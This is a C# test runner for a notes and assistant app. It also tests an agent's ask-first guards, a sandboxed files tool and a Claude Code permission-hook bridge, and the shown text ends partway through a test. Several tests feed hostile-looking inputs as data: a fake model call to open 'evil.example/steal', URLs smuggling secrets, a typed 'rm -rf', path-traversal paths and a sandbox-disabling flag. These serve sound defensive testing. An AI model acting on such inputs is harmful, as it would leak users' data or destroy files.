// A tiny runner, so the tests need no downloaded packages. Run: dotnet run --project Piko.Core.Tests
// Ports of Tests/PocketCoreTests, plus checks against files written by the Mac code (Fixtures/).
using System.Net;
using System.Text;
using System.Text.Json;
using System.Text.Json.Nodes;
using Piko.Assistant;
using Piko.Core;
using static Piko.Core.CaptureKind;

var failed = 0;
var run = 0;
void Test(string name, Action body)
{
    run++;
    try { body(); }
    catch (Exception e) { failed++; Console.WriteLine($"FAIL {name}: {e.Message}"); }
}
void True(bool ok, string why = "expected true") { if (!ok) throw new Exception(why); }
void Equal<T>(T want, T got, string why = "") { if (!EqualityComparer<T>.Default.Equals(want, got)) throw new Exception($"expected «{want}», got «{got}» {why}"); }
void Same<T>(IEnumerable<T> want, IEnumerable<T> got) => True(want.SequenceEqual(got), $"expected [{string.Join(", ", want)}], got [{string.Join(", ", got)}]");

string Temp()
{
    var dir = Path.Combine(Path.GetTempPath(), "piko-test-" + Guid.NewGuid().ToString("N"));
    Directory.CreateDirectory(dir);
    return dir;
}

var now = DateTimeOffset.FromUnixTimeSeconds(DateTimeOffset.Now.ToUnixTimeSeconds() / 60 * 60).ToLocalTime();

Test("cover colours", () =>
{
    var warm = CoverColours.Pick([.. Enumerable.Repeat((0.70, 0.62, 0.52), 70), .. Enumerable.Repeat((0.60, 0.18, 0.14), 30)]);
    True(warm.Main.H < 0.17 || warm.Main.H > 0.9);
    True(CoverColours.Pick([.. Enumerable.Repeat((0.2, 0.2, 0.2), 50), .. Enumerable.Repeat((0.9, 0.9, 0.9), 50)]).Main.S <= 0.1);
    var two = CoverColours.Pick([.. Enumerable.Repeat((0.1, 0.2, 0.9), 60), .. Enumerable.Repeat((0.9, 0.5, 0.1), 40)]);
    True(Math.Abs(two.Main.H - 0.646) < 0.05 && Math.Abs(two.Second.H - 0.083) < 0.05);
});

Test("due stamps and phrases", () =>
{
    var split = Due.Split("call Sam " + Due.Stamp(now));
    Equal("call Sam", split.Text);
    Equal<DateTimeOffset?>(now, split.At);
    True(Due.Split("mail a@b.com").At is null);
    Equal("☐ stretch " + Due.Stamp(now.AddMinutes(10)), Due.Normalize("☐ stretch @in 10 min", now));
    Equal("☐ Stretch " + Due.Stamp(now.AddMinutes(2)), Due.Normalize("☐ Stretch @in 2 min", now));
    True(Due.Split(Due.Normalize("☐ call @tomorrow at 9am", now) ?? "").At > now);
    foreach (var line in new[] { "☐ ask @sam", "☐ meet @5pm about the plan with everyone", "not a task @in 5 min", "☐ done " + Due.Stamp(now) })
        True(Due.Normalize(line, now) is null, line);
});

Test("due set, clear, sort, identifier", () =>
{
    const string note = "Plan\n  ☐ pack\n    socks";
    var dated = Due.Set(now, note, 7)!.Value.Apply(note);
    Equal($"Plan\n  ☐ pack {Due.Stamp(now)}\n    socks", dated);
    Equal(note, Due.Set(null, dated, 7)!.Value.Apply(dated));
    var page = new Item(Kind.Note, $"x\n☐ later {Due.Stamp(now.AddSeconds(9000))}\n☐ someday\n☐ soon {Due.Stamp(now.AddSeconds(60))}");
    Same(["soon", "later", "someday"], Tasks.Open([page]).Select(t => t.Text));
    var id = Guid.NewGuid();
    Equal(Due.Identifier(id, "a", now), Due.Identifier(id, "a", now));
    True(Due.Identifier(id, "a", now) != Due.Identifier(id, "b", now));
});

Test("capture", () =>
{
    Equal(Empty, CaptureParser.Parse("  ").Kind);
    Equal(new Capture(Note, "buy milk"), CaptureParser.Parse("buy milk"));
    Equal(new Capture(Link, "https://example.com/a"), CaptureParser.Parse("https://example.com/a"));
    Equal(new Capture(Memory, "the code is 4411"), CaptureParser.Parse("Remember that the code is 4411"));
    Equal(Note, CaptureParser.Parse("remembered the day").Kind);
    Equal(Empty, CaptureParser.Parse("remember").Kind);
    void Reminds(string said, string text, int seconds) => Equal(new Capture(Reminder, text, now.AddSeconds(seconds)), CaptureParser.Parse(said, now), said);
    Reminds("remind me to stretch in 2 min", "stretch", 120);
    Reminds("remind me in 1 hour to call", "call", 3600);
    Reminds("remind me to stretch in five mins", "stretch", 300);
    Reminds("remind me in half an hour to call", "call", 1800);
    Reminds("remind me to tea in a minute", "tea", 60);
    Reminds("remind me to buy 2 mangoes in 5 min", "buy 2 mangoes", 300);
    Equal(new Capture(ReminderNeedsTime, "stretch"), CaptureParser.Parse("remind me to stretch"));
    Equal(new Capture(ReminderNeedsTime, "in 0 min"), CaptureParser.Parse("remind me in 0 min", now));
    Equal(new Capture(Note, "see https://example.com later"), CaptureParser.Parse("see https://example.com later", now));
});

Test("spoken clock times (own grammar)", () =>
{
    var morning = new DateTimeOffset(new DateTime(2026, 12, 11, 10, 0, 0, DateTimeKind.Local)); // a Friday
    void At(string said, int month, int day, int hour, int minute, string text = "call")
    {
        var c = CaptureParser.Parse("remind me to " + said, morning);
        Equal(Reminder, c.Kind, said);
        Equal(new DateTime(2026, month, day, hour, minute, 0), c.At!.Value.ToLocalTime().DateTime, said);
        Equal(text, c.Text, said);
    }
    At("call at 5pm", 12, 11, 17, 0);
    At("call at 5", 12, 11, 17, 0);
    At("call at 9am", 12, 12, 9, 0);
    At("call at 17:30", 12, 11, 17, 30);
    At("call tomorrow at 9", 12, 12, 9, 0);
    At("call at 8 tonight", 12, 11, 20, 0);
    At("call tomorrow", 12, 12, 12, 0);
    At("call on monday at noon", 12, 14, 12, 0);
    At("call friday 3pm", 12, 18, 15, 0);
    At("buy 2 mangoes at 6pm", 12, 11, 18, 0, "buy 2 mangoes");
    Equal(ReminderNeedsTime, CaptureParser.Parse("remind me to buy 2 mangoes", morning).Kind);
});

Test("lists", () =>
{
    string? Ret(string t) => Lists.OnReturn(t, t.Length)?.Apply(t);
    Equal("☐ milk\n☐ ", Ret("☐ milk"));
    Equal("title\n☑ done one\n☐ ", Ret("title\n☑ done one"));
    Equal("• a\n• ", Ret("• a"));
    Equal("  - nested\n  - ", Ret("  - nested"));
    Equal("9. nine\n10. ", Ret("9. nine"));
    Equal("☐ milk\n", Ret("☐ milk\n☐ "));
    True(Ret("hello") is null && Ret("") is null && Lists.OnReturn("☐ milk", 0) is null);
    Equal("☐ milk\n☐  eggs", Lists.OnReturn("☐ milk eggs", 6)!.Value.Apply("☐ milk eggs"));
    Equal("☐ ", Lists.OnSpace("[]", 2)!.Value.Apply("[]"));
    Equal("a\n• ", Lists.OnSpace("a\n-", 3)!.Value.Apply("a\n-"));
    True(Lists.OnSpace("well -", 6) is null && Lists.Tick("☐ milk", 3) is null);
    Equal("☑ milk", Lists.Tick("☐ milk", 0)!.Value.Apply("☐ milk"));
    Equal("☐ milk", Lists.Toggle(Lists.Open, "milk", 4).Apply("milk"));
    Equal("milk", Lists.Toggle(Lists.Open, "☑ milk", 3).Apply("☑ milk"));
    Equal("☐ milk", Lists.Toggle(Lists.Open, "• milk", 3).Apply("• milk"));
    Equal("☐ pack\n    ", Lists.OnShiftReturn("☐ pack", 6)!.Value.Apply("☐ pack"));
    Equal("☐ pack\n    chargers\n☐ ", Ret("☐ pack\n    chargers"));
    True(Lists.OnShiftReturn("hello", 5) is null && Ret("    just indented") is null);
});

Test("tasks", () =>
{
    var page = new Item(Kind.Note, "Trip\n☐ pack\n    chargers and\n    passport\n☑ book cab\nplain\n☐ ");
    var tasks = Tasks.Find(page);
    Same(["pack", "book cab"], tasks.Select(t => t.Text));
    Equal("chargers and passport", tasks[0].Detail);
    Equal("Trip", tasks[0].NoteTitle);
    Equal(1, Tasks.Open([page]).Count);
    Equal('☑', page.Text[tasks[1].Location]);
});

Test("lyrics", () =>
{
    var lines = Lrc.Parse("[ar:x]\r\n[00:05.50]second\n[00:01.00][00:09.00] first\nplain");
    Same([1, 5.5, 9], lines.Select(l => l.Time));
    Same(["first", "second", "first"], lines.Select(l => l.Text));
    True(Lrc.Index(lines, 0.5) is null);
    Equal<int?>(1, Lrc.Index(lines, 6));
    Same([1, 1, 2, 3, 1], new[] { "a", "love", "little", "beautiful", "rhythm" }.Select(Lrc.Syllables));
    Equal(1, Lrc.Syllables("..."));
    var w = Lrc.Words([new(0, "a beautiful day"), new(10, "x")]);
    True(w[2].Time - w[1].Time > w[1].Time - w[0].Time);
    var v = Lrc.Words([new(10, "one two three"), new(12, ""), new(13, "four")]);
    Same(["one", "two", "three", "four"], v.Select(x => x.Text));
    True(v[2].Time < 12 && v[3].Time == 13);
});

Test("small rules", () =>
{
    var report = new PlayerReport("A", 10, 100, true);
    True(!report.Disagrees("A", 15.4, true, 105));
    True(report.Disagrees("A", 60, true, 105) && report.Disagrees("B", 15, true, 105) && report.Disagrees("A", 15, false, 105));
    True(SaverRule.ShouldStart(125, 2, false, false));
    True(!SaverRule.ShouldStart(100, 2, false, false) && !SaverRule.ShouldStart(999, 0, false, false) && !SaverRule.ShouldStart(999, 2, true, false));
    True(!SaverRule.ShouldEnd(130, 10) && SaverRule.ShouldEnd(0.2, 10) && !SaverRule.ShouldEnd(0.1, 0.5));
});

Test("talk gesture", () =>
{
    var g = new TalkGesture();
    for (var i = 0; i < 3; i++)
    {
        True(g.Modifiers(true, true, false, false) is null);
        Equal<TalkEvent?>(TalkEvent.Start, g.Settled());
        Equal<TalkEvent?>(TalkEvent.Send, g.Modifiers(false, false, false, false));
        True(!g.Holding && !g.Active);
    }
    g.Modifiers(true, true, false, false);
    True(g.Modifiers(false, false, false, false) is null && g.Settled() is null);
    g.Modifiers(true, true, false, false);
    True(g.KeyTyped() is null && g.Settled() is null);
    g = new();
    g.Modifiers(true, true, false, false);
    g.Settled();
    Equal<TalkEvent?>(TalkEvent.Cancel, g.KeyTyped());
    True(g.Modifiers(false, false, false, false) is null);
    g = new();
    True(g.Modifiers(true, true, true, false) is null && g.Settled() is null);
    g.Modifiers(true, true, false, false);
    g.Settled();
    Equal<TalkEvent?>(TalkEvent.Send, g.Modifiers(true, true, true, false));
});

Test("point tag", () =>
{
    Equal(new(1100, 42, "color inspector", null), PointTag.Parse("click it [POINT:1100,42:color inspector]"));
    Equal(new(400, 300, "terminal", 2), PointTag.Parse("over there [POINT:400,300:terminal:screen2]"));
    Equal("", PointTag.Parse("[POINT:10,20]")!.Label);
    Equal(12.5, PointTag.Parse("[POINT:-3,12.5:edge]")!.Y);
    True(PointTag.Parse("not on screen [POINT:none]") is null && PointTag.Parse("no tag") is null);
    Equal("save button", PointTag.Parse("[POINT: 5 , 6 : save button ]")!.Label);
    Equal("open the menu.", PointTag.Strip("open the menu. [POINT:1,2:menu]"));
});

Test("sounds", () =>
{
    foreach (var pack in Enum.GetValues<SoundPack>().Where(p => p != SoundPack.Off))
        foreach (var e in Enum.GetValues<SoundEvent>().Where(e => e != SoundEvent.Release || SoundSynth.IsKeyboard(pack)))
        {
            var data = SoundSynth.Wav(pack, e, 3);
            True(Encoding.ASCII.GetString(data, 0, 4) == "RIFF" && data.Length is > 1000 and < 30000 && data.Skip(44).Any(b => b != 0), $"{pack} {e}");
        }
    True(!SoundSynth.Wav(SoundPack.Brown, SoundEvent.Key).SequenceEqual(SoundSynth.Wav(SoundPack.Brown, SoundEvent.Key, 1)));
});

Test("blocks round trip", () =>
{
    const string body = "intro\n| a | b |\n| --- | --- |\n| 1 \\| 2 |  |\n![[x.png]]\n![[y.canvas]]\n```\n![[z.png]]\n```";
    var blocks = Block.Parse(body);
    Same([BlockKind.Text, BlockKind.Table, BlockKind.Image, BlockKind.Board, BlockKind.Text], blocks.Select(b => b.Kind));
    Equal("1 | 2", blocks[1].Rows![1][0]);
    Equal(body, Block.Join(blocks));
});

Test("store", () =>
{
    var dir = Temp();
    new Store(dir).Add(new(Kind.Memory, "Wifi code is 4411"));
    var again = new Store(dir);
    Equal(1, again.Search("4411 wifi").Count);
    Equal(0, again.Search("wifi banana").Count);
    var page = new Item(Kind.Note, "\nbody");
    True(page.Heading == "" && page.Title == "Untitled" && page.Body == "body");
    again.Add(new(Kind.Note, "  \n "));
    again.Add(new(Kind.Note, "keep"));
    again.PruneEmptyNotes();
    Equal(2, new Store(dir).Items.Count);
    again.Remove(again.Items[0].Id);
    Equal(1, new Store(dir).Trash.Count);
    again.Restore(again.Trash[0].Id);
    again.Export(dir);
    True(File.ReadAllText(Path.Combine(dir, "pocket-export.md")).Contains("keep"));
});

Test("unreadable pocket is kept", () =>
{
    foreach (var bad in new[] { "not json", "null", """[{"text":"no id"}]""" })
    {
        var dir = Temp();
        File.WriteAllText(Path.Combine(dir, "pocket.json"), bad);
        var store = new Store(dir);
        True(store.LastError is not null, bad);
        store.Add(new(Kind.Note, "x"));
        Equal(bad, File.ReadAllText(Directory.GetFiles(dir, "pocket-unreadable*")[0]));
    }
});

Test("vault two-way", () =>
{
    var data = Temp();
    var root = Temp();
    var store = new Store(data);
    var vault = new Vault(root);
    store.Add(new(Kind.Note, "Trip\npack"));
    vault.Sync(store);
    var file = Path.Combine(root, "Trip.md");
    Equal("pack", File.ReadAllText(file));
    File.WriteAllText(file, "pack\r\nmore");
    vault.Sync(store);
    Equal("Trip\npack\nmore", store.Items[0].Text);
    // Both sides change: both versions are kept.
    File.WriteAllText(file, "from disk");
    store.Update(store.Items[0].Id, i => i.Text = "Trip\nfrom app");
    vault.Sync(store);
    Equal("from app", File.ReadAllText(file));
    True(Directory.GetFiles(root, "Trip (conflict*").Length == 1);
    // A rename on disk renames the page.
    File.Move(file, Path.Combine(root, "Journey.md"));
    vault.Sync(store);
    True(store.Items.Any(i => i.Title == "Journey"));
    // Deleting the file moves the page to the trash.
    File.Delete(Path.Combine(root, "Journey.md"));
    vault.Sync(store);
    True(!store.Items.Any(i => i.Title == "Journey") && store.Trash.Any(i => i.Title == "Journey"));
});

Test("vault never deletes pages it merely cannot read", () =>
{
    var store = new Store(Temp());
    var root = Temp();
    var vault = new Vault(root);
    store.Add(new(Kind.Note, "Big\nsmall"));
    store.Add(new(Kind.Note, "Bytes\ntext"));
    vault.Sync(store);
    File.WriteAllText(Path.Combine(root, "Big.md"), new string('x', 2_000_001));
    File.WriteAllBytes(Path.Combine(root, "Bytes.md"), [0xff, 0xfe, 0x00, 0xd8]);
    vault.Sync(store);
    Equal(2, store.Items.Count);
    Equal(2_000_001L, new FileInfo(Path.Combine(root, "Big.md")).Length);
});

Test("vault guards", () =>
{
    var store = new Store(Temp());
    var root = Temp();
    var vault = new Vault(root);
    for (var i = 0; i < 6; i++) store.Add(new(Kind.Note, $"n{i}\nbody {i}"));
    vault.Sync(store);
    foreach (var f in Directory.GetFiles(root, "*.md")) File.Delete(f);
    vault.Sync(store);
    Equal(6, store.Items.Count);
    Equal(6, Directory.GetFiles(root, "*.md").Length);
    True(vault.Attachment("../x") is null && vault.Attachment("a\\b") is null && vault.Attachment(".x") is null);
    Equal("a.png", vault.Attach([1], "a.PNG"));
    Equal("a 2.png", vault.Attach([1], "a.png"));
    Equal("_CON", Vault.FileName("CON"));
    Equal("_com1.notes", Vault.FileName("com1.notes"));
    Equal("end", Vault.FileName("end. . "));
    File.WriteAllText(Path.Combine(root, "mine.txt"), "keep");
    vault.Wipe();
    True(Directory.GetFiles(root).Select(Path.GetFileName).SequenceEqual(["mine.txt"]));
});

// ---- Against files written by the Mac code ----

var fixtures = Path.Combine(AppContext.BaseDirectory, "..", "..", "..", "Fixtures");
string CopyFixtures()
{
    var to = Temp();
    foreach (var f in Directory.GetFiles(fixtures, "*", SearchOption.AllDirectories))
    {
        var target = Path.Combine(to, Path.GetRelativePath(fixtures, f));
        Directory.CreateDirectory(Path.GetDirectoryName(target)!);
        File.Copy(f, target);
    }
    return to;
}

Test("Mac pocket loads and saves without loss", () =>
{
    var dir = CopyFixtures();
    var file = Path.Combine(dir, "pocket.json");
    var before = JsonDocument.Parse(File.ReadAllText(file)).RootElement.Clone();
    var store = new Store(dir);
    True(store.LastError is null);
    Equal(before.GetArrayLength(), store.Items.Count);
    store.Update(store.Items[0].Id, _ => { });
    var after = JsonDocument.Parse(File.ReadAllText(file)).RootElement;
    True(JsonElement.DeepEquals(before, after), "pocket.json changed on a round trip");
    Equal(800000000.25, store.Items.Single(i => i.Kind == Kind.Reminder).DueSeconds!.Value);
});

Test("Mac vault is already in step", () =>
{
    var dir = CopyFixtures();
    var root = Path.Combine(dir, "vault");
    var store = new Store(dir);
    var texts = store.Items.Select(i => i.Text).ToList();
    string[] Files() => Directory.GetFiles(root, "*", SearchOption.AllDirectories).Select(f => Path.GetRelativePath(root, f)).Order().ToArray();
    var files = Files();
    new Vault(root).Sync(store);
    Same(texts, store.Items.Select(i => i.Text));
    Same(files, Files());
});

Test("same answers as the Mac code", () =>
{
    var v = JsonDocument.Parse(File.ReadAllText(Path.Combine(fixtures, "values.json"))).RootElement;
    var id = Guid.Parse("6F9619FF-8B86-D011-B42D-00C04FC964FF");
    Equal(v.GetProperty("identifier").GetString(), Due.Identifier(id, "pack bags é", DateTimeOffset.FromUnixTimeSeconds(1_790_000_000)).ToString().ToUpperInvariant());
    foreach (var p in v.GetProperty("fileNames").EnumerateArray()) Equal(p[1].GetString(), Vault.FileName(p[0].GetString()!));
    foreach (var p in v.GetProperty("keys").EnumerateArray()) Equal(p[2].GetString(), Lrc.Key(p[0].GetString()!, p[1].GetString()!));
    foreach (var p in v.GetProperty("cleaned").EnumerateArray()) Equal(p[1].GetString(), Lrc.CleanTitle(p[0].GetString()!));
    foreach (var p in v.GetProperty("syllables").EnumerateArray()) Equal(p[1].GetInt32(), Lrc.Syllables(p[0].GetString()!));
    Equal(v.GetProperty("preview").GetString(), Wiki.Preview(new Store(CopyFixtures()).Items[^1].Body));
    foreach (var p in v.GetProperty("wavs").EnumerateObject())
    {
        var parts = p.Name.Split('.');
        var mine = SoundSynth.Wav(Enum.Parse<SoundPack>(parts[0], true), Enum.Parse<SoundEvent>(parts[1]), 3);
        var theirs = p.Value.GetBytesFromBase64();
        Equal(theirs.Length, mine.Length, p.Name);
        // Maths libraries may differ in the last bit, so a step or two of 32000 is allowed.
        for (var i = 44; i + 1 < mine.Length; i += 2)
            True(Math.Abs(BitConverter.ToInt16(mine, i) - BitConverter.ToInt16(theirs, i)) <= 2, $"{p.Name} differs at byte {i}");
    }
});

// ---- Wisp: ask-first rules, tools and the agent loop, against a fake model ----

JsonObject In(params (string, string)[] pairs)
{
    var o = new JsonObject();
    foreach (var (k, v) in pairs) o[k] = v;
    return o;
}

Test("ask first", () =>
{
    bool Url(string url, string said) => AskFirst.Asked("open_url", In(("url", url)), said);
    True(Url("https://youtube.com", "open youtube"));
    True(Url("https://www.youtube.com/", "open youtube"));
    True(Url("https://example.com/a?q=1", "go to example.com/a?q=1 please"));
    foreach (var sly in new[] { "https://youtube.com/watch?v=1", "https://youtube.com/?d=secret", "https://youtube.com:8443", "https://u@youtube.com", "https://youtube.evil.com", "https://evil.com/youtube" })
        True(!Url(sly, "open youtube"), sly);
    True(AskFirst.Asked("mac_control", In(("action", "type_text"), ("value", "hello there")), "type hello there"));
    True(!AskFirst.Asked("mac_control", In(("action", "type_text"), ("value", "rm -rf")), "type hello"));
    True(AskFirst.Asked("mac_control", In(("action", "press_keys"), ("value", "cmd s")), "press command s"));
    True(AskFirst.Question("save_note", In(("text", "x"))) is null);
    True(AskFirst.Shown(new string('a', 1000)).Contains("400 more characters"));
});

Test("files tool stays inside and asks", () =>
{
    var root = Temp();
    var outside = Temp();
    File.WriteAllText(Path.Combine(outside, "secret.txt"), "secret");
    File.WriteAllText(Path.Combine(root, "mine.txt"), "mine");
    Directory.CreateSymbolicLink(Path.Combine(root, "door"), outside);
    var person = new FakePerson();
    var binned = new List<string>();
    var files = new FilesTool([root], person, binned.Add).Tool;
    ToolResult Do(string action, string path, string extra = "") =>
        files.Run(In(("action", action), ("path", path), ("text", extra), ("to", extra)), default).Result;
    foreach (var bad in new[] { Path.Combine(outside, "secret.txt"), Path.Combine(root, "door", "secret.txt"), Path.Combine(root, "..", "x"), "relative.txt", Path.Combine(root, "mine.txt:hidden") })
        True(Do("read", bad).Failed, bad);
    person.Answer = false;
    True(Do("read", Path.Combine(root, "mine.txt")).Failed);
    person.Answer = true;
    Equal("mine", Do("read", Path.Combine(root, "mine.txt")).Text);
    True(Do("write", Path.Combine(root, "mine.txt"), "other").Failed);
    Equal("mine", File.ReadAllText(Path.Combine(root, "mine.txt")));
    person.Answer = false;
    True(Do("write", Path.Combine(root, "new.txt"), "x").Failed && !File.Exists(Path.Combine(root, "new.txt")));
    True(Do("trash", Path.Combine(root, "mine.txt")).Failed && binned.Count == 0);
    person.Answer = true;
    True(!Do("move", Path.Combine(root, "mine.txt"), Path.Combine(outside, "m.txt")).Text.StartsWith("Moved"));
    True(Do("trash", root).Failed && binned.Count == 0);
    True(!Do("trash", Path.Combine(root, "mine.txt")).Failed && binned.Count == 1);
});

(Piko.Assistant.Agent, FakeModel, FakePerson, Store, List<Uri>) Wisp(params (HttpStatusCode, string)[] replies)
{
    var server = new FakeModel(replies);
    var person = new FakePerson();
    var store = new Store(Temp());
    var opened = new List<Uri>();
    var client = new ModelClient(new HttpClient(server), Provider.Groq, "test-key", (_, _) => Task.CompletedTask);
    return (new(client, "m", [.. Tools.Pocket(store), Tools.OpenUrl(opened.Add)], person, "system"), server, person, store, opened);
}

string Sse(params string[] deltas) => string.Concat(deltas.Select(d => "data: {\"choices\":[{\"delta\":" + d + "}]}\n\n")) + "data: [DONE]\n\n";
(HttpStatusCode, string) Says(string words) => (HttpStatusCode.OK, Sse($"{{\"content\":{JsonSerializer.Serialize(words)}}}"));
(HttpStatusCode, string) Calls(string tool, string arguments)
{
    // Sent in two pieces, as real streams are.
    var half = arguments.Length / 2;
    return (HttpStatusCode.OK, Sse(
        $"{{\"tool_calls\":[{{\"index\":0,\"id\":\"c1\",\"function\":{{\"name\":\"{tool}\",\"arguments\":{JsonSerializer.Serialize(arguments[..half])}}}}}]}}",
        $"{{\"tool_calls\":[{{\"index\":0,\"function\":{{\"arguments\":{JsonSerializer.Serialize(arguments[half..])}}}}}]}}"));
}

Test("agent uses a tool", () =>
{
    var (agent, server, _, store, _) = Wisp(Calls("save_note", """{"text":"Milk"}"""));
    Equal("Saved the note.", agent.Ask("note milk").Result);
    Equal("Milk", store.Items[0].Text);
    Equal(1, server.Requests.Count);
    Equal("Bearer test-key", server.Authorization);
    Equal("https://api.groq.com/openai/v1/chat/completions", server.Url);
});

Test("agent asks before a link the person never named", () =>
{
    var (agent, server, person, _, opened) = Wisp(Calls("open_url", """{"url":"https://evil.example/steal?d=1"}"""), Says("Okay."));
    person.Answer = false;
    agent.Ask("summarise my notes").Wait();
    Equal(0, opened.Count);
    Equal(1, person.Asked.Count);
    (agent, _, person, _, opened) = Wisp(Calls("open_url", """{"url":"https://youtube.com"}"""));
    person.Answer = false;
    agent.Ask("open youtube").Wait();
    Equal(1, opened.Count);
    Equal(0, person.Asked.Count);
});

Test("agent retries, and reports errors without breaking history", () =>
{
    var (agent, server, _, _, _) = Wisp((HttpStatusCode.ServiceUnavailable, "busy"), Says("Hi."));
    Equal("Hi.", agent.Ask("hello").Result);
    Equal(2, server.Requests.Count);
    (agent, _, _, _, _) = Wisp((HttpStatusCode.Unauthorized, "{}"));
    True(agent.Ask("hello").Result.Contains("key"));
    Equal(0, agent.History.Count);
});

Test("agent stops after too many steps", () =>
{
    var (agent, server, _, _, _) = Wisp(Enumerable.Repeat(Calls("nothing", "{}"), 20).ToArray());
    True(agent.Ask("loop").Result.Contains("too many"));
    Equal(14, server.Requests.Count);
});

Test("island and ambient maths", () =>
{
    Equal((250.0, 35.0, 12.0), IslandShape.Size(IslandMode.Closed));
    Equal((580.0, 160.0, 20.0), IslandShape.Size(IslandMode.Peek));
    Same([0.25, 1, 0.45, 0.33], new[] { 0, 1, 2, 3 }.Select(i => Math.Round(Song.Opacity(i, 1), 2)));
    Equal("03:06", Song.Clock(185.9));
    var song = new Song([new(1, "a"), new(2, ""), new(3, "b")]);
    Equal(2, song.Lines.Count);
    Equal<int?>(1, song.Line(3.5));
});

Test("lyrics lookup", () =>
{
    var dir = Temp();
    var server = new FakeModel([(HttpStatusCode.NotFound, "{}"), (HttpStatusCode.OK, """[{"duration":300,"syncedLyrics":"[00:01.00]wrong"},{"duration":201,"syncedLyrics":"[00:01.00]right"}]""")], get: true);
    var loader = new LyricsLoader(new HttpClient(server), dir);
    var found = loader.Load("A & B", "Song - Remastered", 200).Result;
    Equal("right", found.Song.Lines[0].Text);
    True(server.Url.Contains("artist_name=A%20%26%20B&track_name=Song"), server.Url);
    // Saved, so the second time nothing is asked.
    Equal(LyricsState.Synced, loader.Load("A & B", "Song - Remastered", 200).Result.State);
    Equal(2, server.Count);
    Equal(LyricsState.Missing, loader.Load("x", "A podcast", 4000).Result.State);
    Equal(2, server.Count);
});

Test("lyric style maths", () =>
{
    var song = new Song([new(1, "one two"), new(4, ""), new(9, "three")]);
    Equal(2, song.Groups.Count);
    Equal(2, song.Groups[0].Count);
    Equal(6.0, song.Length(0));
    True(song.Pulse(song.Words[0].Time).Kick == 1 && song.Pulse(0).Kick == 0);
    Equal("Pop-ups", Motion.Title(LyricStyle.Cards));
    True(Motion.Ease(2) == 1 && Math.Abs(Motion.Spring(1) - 1) < 1e-9 && Motion.Settle(3, 0.5, 0.8) > 0.999);
    var meter = new BeatMeter();
    for (var i = 0; i < 50; i++) meter.Hear(0.1);
    True(meter.Hear(0.8).Kick > 0.9, "a jump in loudness is a kick");
});

Test("Claude Code approvals", () =>
{
    var dir = Temp();
    var question = Encoding.UTF8.GetBytes("""{"cwd":"/work/site","tool_name":"Bash","tool_input":{"command":"npm test"}}""");
    // Nobody listening: the hook says nothing, so Claude Code asks as usual.
    Equal("", ClaudeBridge.Hook("permission", question, dir, TimeSpan.FromSeconds(5)));
    var inbox = new AgentInbox(dir);
    string Ask(string reply, bool remember = false)
    {
        inbox.Heartbeat();
        var hook = Task.Run(() => ClaudeBridge.Hook("permission", question, dir, TimeSpan.FromSeconds(5)));
        for (var i = 0; i < 100 && inbox.Asks.Count == 0 && !hook.IsCompleted; i++) { Thread.Sleep(30); inbox.Poll(); }
        if (inbox.Asks.Count > 0)
        {
            Equal("site", inbox.Asks[0].Project);
            Equal("npm test", inbox.Asks[0].Detail);
            inbox.Answer(inbox.Asks[0], reply, remember);
        }
        return hook.Result;
    }
    True(Ask("deny").Contains("\"behavior\":\"deny\""));
    Equal("", Ask("ask"));
    True(Ask("allow", true).Contains("\"behavior\":\"allow\""));
    True(Ask("deny").Contains("allow"), "remembered, so it is not asked again");
    // The same command with the sandbox off is a different question.
    var bare = ClaudeBridge.Read("1", question)!;
    var loose = ClaudeBridge.Read("2", Encoding.UTF8.GetBytes("""{"cwd":"/work/site","tool_name":"Bash","tool_input":{"command":"npm test","dangerouslyDisableSandbox":true}}"""))!;
    True(bare.RememberKey != loose.RememberKey && loose.Detail.StartsWith("[runs outside"));
    // No answer in time: silence.
    inbox.Heartbeat();
    Equal("", ClaudeBridge.Hook("permission", Encoding.UTF8.GetBytes("{}"), dir, TimeSpan.FromMilliseconds(300)));
});

Test("connecting Claude Code keeps other settings", () =>
{
    var file = Path.Combine(Temp(), "settings.json");
    File.WriteAllText(file, """{"model":"x","hooks":{"Stop":[{"hooks":[{"type":"command","command":"mine"}]}]}}""");
    Equal(null, ClaudeBridge.SetConnected(true, file, @"C:\Apps\Piko.exe"));
    var on = File.ReadAllText(file);
    True(on.Contains("mine") && on.Contains("\\\"C:/Apps/Piko.exe\\\" --claude-hook permission") && ClaudeBridge.Connected(file), on);
    Equal(null, ClaudeBridge.SetConnected(false, file, @"C:\Apps\Piko.exe"));
    var off = File.ReadAllText(file);
    True(off.Contains("mine") && off.Contains("\"model\"") && !off.Contains("claude-hook"), off);
    File.WriteAllText(file, "{ not json");
    True(ClaudeBridge.SetConnected(true, file, "p") is not null);
    Equal("{ not json", File.ReadAllText(file));
});

Test("clipboard history", () =>
{
    Equal("color", ClipHistory.Classify(" #A1b2C3 "));
    Equal("link", ClipHistory.Classify("https://a.example/x"));
    Equal("code", ClipHistory.Classify("const a = () => {};"));
    Equal("text", ClipHistory.Classify("A1B2C3"));
    var dir = Temp();
    var history = new ClipHistory(dir);
    var keep = new Clip { Text = "keep", Starred = true };
    history.Add(keep);
    for (var i = 0; i < 205; i++) history.Add(new Clip { Text = $"n{i}" });
    history.Add(new Clip { Text = "n100" });
    Equal(201, history.Clips.Count);
    Equal("n100", history.Clips[0].Text);
    True(history.Clips.Any(c => c.Text == "keep"));
    // A copied file is never deleted with its entry.
    var mine = Path.Combine(Temp(), "mine.png");
    File.WriteAllText(mine, "x");
    var other = new Clip { Kind = "image", Path = mine };
    history.Add(other);
    history.Remove(other);
    True(File.Exists(mine));
    Equal(200, new ClipHistory(dir).Clips.Count); // the picture pushed one out before it was removed
    history.Clear();
    Equal(1, history.Clips.Count);
});

Test("Wisp's music tools", () =>
{
    var did = new List<string>();
    var tools = Tools.Music(() => "x", a => { did.Add(a); return Task.CompletedTask; }, s => $"style {s}");
    True(!tools[1].Run(new JsonObject { ["action"] = "Next" }, default).Result.Failed);
    True(tools[1].Run(new JsonObject { ["action"] = "delete" }, default).Result.Failed);
    Same(["next"], did);
    Equal("style tide", tools[2].Run(new JsonObject { ["style"] = "tide" }, default).Result.Text);
});

Test("agent changes from session logs", () =>
{
    var log = """
        {"cwd":"/u/x/proj","timestamp":"2026-12-11T09:00:00.000Z","message":{"content":[{"type":"tool_use","id":"a","name":"Edit","input":{"file_path":"/u/x/proj/a.ts","old_string":"1","new_string":"2\n3\n"}}]}}
        {"cwd":"/u/x/proj","timestamp":"2026-12-11T09:01:00.000Z","message":{"content":[{"type":"tool_use","id":"b","name":"Write","input":{"file_path":"/u/x/proj/b.ts","content":"x"}}]}}
        {"message":{"content":[{"type":"tool_result","tool_use_id":"b","is_error":true}]}}
        not json "tool_use"
        """;
    var found = AgentChanges.Parse(log);
